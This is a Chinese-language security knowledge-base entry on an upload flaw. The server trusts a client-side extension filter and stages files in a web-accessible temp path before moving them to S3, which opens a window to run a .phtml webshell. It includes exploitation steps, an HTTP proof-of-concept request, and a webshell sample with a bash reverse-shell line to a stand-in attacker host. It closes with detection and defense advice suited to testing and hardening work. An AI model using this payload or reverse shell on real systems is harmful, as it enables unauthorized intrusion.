---
id: web-generic-file-upload-clientside-filter-temp-path-s3-transfer-window-rce
title: 前端后缀过滤绕过 + 上传先落 Web 服务器再转 S3：临时路径窗口期访问 .phtml 执行 webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: upload-local-temp-path-s3-transfer-window-rce
tags:
- web
- file-upload
- s3
- object-storage
- temp-file
- race-window
- webshell
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1264
  verified_at: '2026-12-14T18:29:08+08:00'
  notes: 已对照原文与截图核对：Banned file extension 前端拦截、Burp 改 filename=info.phtml 成功、响应泄露 /var/www/html 临时路径与 s3-ap-southeast-1 地址、Intruder 200（105198/105272）与 404 交替、临时 .phtml 执行 phpinfo 与 www-data 反弹 shell 均与图 07-11 一致；未给版本，已 clear
url: /docs/web/generic/file-upload/web-generic-file-upload-clientside-filter-temp-path-s3-transfer-window-rce/
draft: false
kb_aliases:
- 上传临时文件窗口 RCE
- S3 转存前本地文件
- .phtml 临时路径
- 上传先落本地再转对象存储
- 上传路径爆破 getshell
---

## 一句话结论

上传功能只在前端限制后缀、后端先接收文件到 Web 服务器临时路径再异步转存到 AWS S3；攻击者用 Burp 把 `.jpg` 改成 `.phtml` 上传后，响应泄露了服务器临时路径，在文件被转走前的窗口期（HTTP 200）访问该 `.phtml` 即可执行 PHP 代码，拿到 webshell。

## 原理

- **客户端过滤**：上传页用前端 JS 判断后缀，直接选 `.phtml` 会被拒绝（弹窗 Banned file extension）；但服务端没有同样的白名单，Burp 改 multipart `filename` 即可把 `.phtml` 送到后端。
- **先落本地再转存**：后端把文件写到 Web 服务器上的临时目录（响应中出现 `/var/www/html/redacted/../redacted/info.phtml`、`Uploading part 2 of ...`、`Uploaded ... to https://storage-redacted.s3-ap-southeast-1.amazonaws.com/...`），随后转存到 S3 并从本地删除。
- **窗口期**：文件在本地存在的短时间内可通过 Web URL 访问（HTTP 200），转存完成后变为 404；攻击者对临时路径做 Burp Intruder 爆破，按状态码/长度筛选出 200 的路径，即为本地残留的 `.phtml`。
- **执行**：`.phtml` 在 Web 目录内被 PHP 解析执行；上传内容为 `<?php phpinfo(); ?>` 或反弹 shell 一句话，访问临时路径即可执行，权限为 Web 进程（本例 `www-data`）。
- **为什么成立**：服务端信任前端后缀校验、允许脚本后缀落盘，且“本地临时存储→对象存储”的转存不是原子操作，留下了可访问窗口；对象存储本身不执行 PHP，但本地窗口足以 RCE。

## 触发条件

- 上传接口只在前端校验后缀，后端不校验或黑名单不全（允许 `.phtml` 等可解析后缀）。
- 文件先写入 Web 根内/可被 Web 访问的临时目录，再异步转存对象存储（S3/OSS/COS）。
- Web 服务器把该后缀交给 PHP 解析（Apache/Nginx + PHP-FPM 配置）。
- 攻击者可上传并能在窗口期访问临时路径；临时路径可预测或可从响应/爆破获得。

## 利用步骤

1. 登录上传功能，先按正常 `.jpg` 上传，抓取 multipart 请求，确认响应中是否泄露服务器本地路径与对象存储 URL。
2. 用 Burp 把 `filename` 改为 `info.phtml`，内容为 `<?php phpinfo(); ?>`，放行上传。
3. 从响应中提取本地路径（如 `/var/www/html/.../info.phtml`）并映射为 Web URL；若响应不完整，对目录/文件名做字典爆破。
4. 用 Burp Intruder 在文件上传后立即高频请求候选 URL，按响应码筛选 200（文件尚在本地）；转存后同一 URL 变 404。
5. 访问 200 的 `.phtml` 确认代码执行，把内容换成反弹 shell/一句话木马，获取 shell。
6. 权限确认（`whoami`/`id`），继续后渗透。

## PoC

```http
POST /user/upload.php HTTP/1.1
Host: target
Cookie: <已登录会话>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

------WebKitFormBoundary...
Content-Disposition: form-data; name="file"; filename="info.phtml"
Content-Type: application/octet-stream

<?php phpinfo(); ?>
------WebKitFormBoundary...--
```

```text
# 响应（节选）：
/var/www/html/redacted/../redacted/info.phtml
Uploading part 2 of /var/www/html/redacted/../redacted/info.phtml.
Uploaded /var/www/html/redacted/../redacted/info.phtml to https://storage-redacted.s3-ap-southeast-1.amazonaws.com/...
```

```text
# 窗口期访问：
GET /redacted/info.phtml  -> 200（phpinfo 执行）
# 转存完成后同一 URL -> 404
```

```php
// webshell 内容示例
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/attacker/1337 0>&1'"); ?>
```

说明：原文用 Burp 改后缀上传 `info.phtml`，响应泄露本地路径与 S3 地址；Intruder 爆破显示部分请求 200（105198/105272 字节）其余 404；访问临时 `.phtml` 后拿到 `www-data` 反弹 shell（截图）。本 worker 未复跑。

## 变体与关联

- 变体：可解析后缀按目标配置调整（`.php`、`.php5`、`.pht`、`.phtml`、`.phar`）；若临时目录不可 Web 访问，可尝试路径穿越/软链接/上传目录配置错误。
- 变体：转存窗口可能极短，可边上传边高频请求，或上传大文件延长本地处理时间；也可利用响应中的路径直接定位。
- 关联：[[web-generic-file-upload-clientside-js-whitelist-bypass]]（仅前端后缀校验的通用绕过）；[[web-generic-file-upload-presigned-url-response-content-type-xss]]（对象存储/预签名 URL 相关）；[[web-generic-ssrf-resumable-range-download-302-follow-stored-file-echo]]（另一个“本地/远端转存窗口”思路）。
- 边界：后端校验后缀/MIME/内容、临时目录不在 Web 根或禁止脚本执行、转存为同步且无窗口、对象存储直接对外而本地不落盘时失效。

## 检测与防御

- 检测：上传请求 `filename` 后缀与前端白名单不一致；Web 目录短时间内出现 `.phtml/.php` 等脚本文件并伴随访问；上传后立即对同一路径的高频请求（爆破特征）；S3 转存日志与本地临时文件创建/删除记录。
- 防御：服务端强制后缀/MIME/内容白名单（脚本后缀一律拒绝并重命名）；上传目录禁止脚本解析（`php_admin_flag engine off`/Nginx location 不转 PHP）；临时文件放在 Web 根外，转存完成前不可访问；上传后立即删除本地文件并做原子操作。
- 加固：上传接口鉴权与频率限制；对上传文件做病毒/内容扫描；Web 进程最小权限，禁用危险函数。
